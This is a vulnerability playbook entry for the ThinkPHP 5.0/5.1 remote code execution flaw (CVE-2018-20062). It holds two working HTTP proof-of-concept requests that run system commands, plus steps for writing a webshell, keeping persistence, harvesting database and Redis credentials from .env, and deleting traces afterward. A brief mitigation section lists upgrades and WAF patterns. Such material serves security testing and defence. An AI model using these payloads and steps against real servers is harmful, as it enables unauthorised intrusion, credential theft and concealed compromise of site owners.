---
title: ThinkPHP 5.x Method Injection / Routing RCE
cve: CVE-2018-20062 (same family: CVE-2019-9082, etc.)
severity: critical
cvss: 9.8
product: ThinkPHP 5.0.x / 5.1.x
versions: 5.0.5 - 5.0.23, 5.1.0 - 5.1.30 (unpatched)
ports: 80, 443
keywords: thinkphp, invokefunction, _method, __construct, filter, rce
verified: false
sources: NVD / vendor advisories / public analyses (see references at end)
---

## Fingerprinting

- Error page shows `ThinkPHP`; `X-Powered-By: ThinkPHP`; `/index.php?s=...` routing style.

## Prerequisites

- Debug enabled or route accessible; 5.0/5.1 unpatched.

## PoC

5.0 routing form:

```http
POST /index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id HTTP/1.1
Host: target
Content-Length: 0
```

5.1 method injection form:

```http
POST /index.php?s=index/index/index HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 55

_method=__construct&filter[]=system&method=get&get[]=id
```

## Exploitation Steps

1. Try both forms (5.0 uses `invokefunction`, 5.1 uses `_method=__construct`); output in response means RCE.
2. If no output, switch to `filter[]=assert`, `filter[]=call_user_func` combinations, or use `vars[0]=file_put_contents` to write a webshell to `public/`.
3. Persistence: write `shell.php` alongside `public/index.php`; the ThinkPHP entry file directory is often writable.
4. Privilege escalation: read `.env` to obtain DB/Redis credentials; ThinkPHP commonly uses Redis for caching, and unauthenticated Redis access is common.
5. Cleanup: delete `runtime/` cache and the written webshell; check for anomalous files under `application/`.

## Fix and Mitigation

- Upgrade to 5.0.24 / 5.1.31 or later (or migrate to 6.x); disable `app_debug`.
- Interim: WAF blocks on `invokefunction`, `_method=__construct`, `filter[]=`.

## References

- NVD CVE-2018-20062; ThinkPHP security advisories; same-family CVE-2019-9082.
